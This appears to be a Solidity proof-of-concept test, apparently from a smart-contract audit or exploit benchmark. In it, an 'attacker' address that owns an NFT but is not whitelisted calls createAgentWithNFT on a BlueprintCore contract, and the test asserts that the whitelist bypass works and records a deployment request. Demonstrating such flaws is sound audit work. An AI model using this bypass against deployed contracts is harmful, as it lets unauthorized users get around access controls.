// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L02_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        address attacker = makeAddr("attacker");
        _attacker(attacker);

        // attacker owns an NFT but is NOT whitelisted
        vm.startPrank(attacker);
        nft.mint(attacker, 42);
        vm.stopPrank();

        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (projectId, "base64Proposal", dummyAddress, "app.crestal.network", 42)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-whitelisted user could not create agent");

        // agent was actually created: deployment request recorded for attacker
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "no deployment request created");
        (, uint8 st,) = _status(reqId);
        assertTrue(st != 0, "request not registered");
    }

    function _status(bytes32 reqId) private view returns (address, uint8, string memory) {
        // helper to keep stack small
        (BlueprintCore.DeploymentStatus memory ds) = _ds(reqId);
        return (ds.deployWorkerAddr, uint8(ds.status), blueprint.getDeploymentProof(reqId));
    }

    function _ds(bytes32 reqId) private view returns (BlueprintCore.DeploymentStatus memory) {
        (BlueprintCore.Status s, address w) = blueprint.requestDeploymentStatus(reqId);
        BlueprintCore.DeploymentStatus memory ds;
        ds.status = s;
        ds.deployWorkerAddr = w;
        return ds;
    }
}
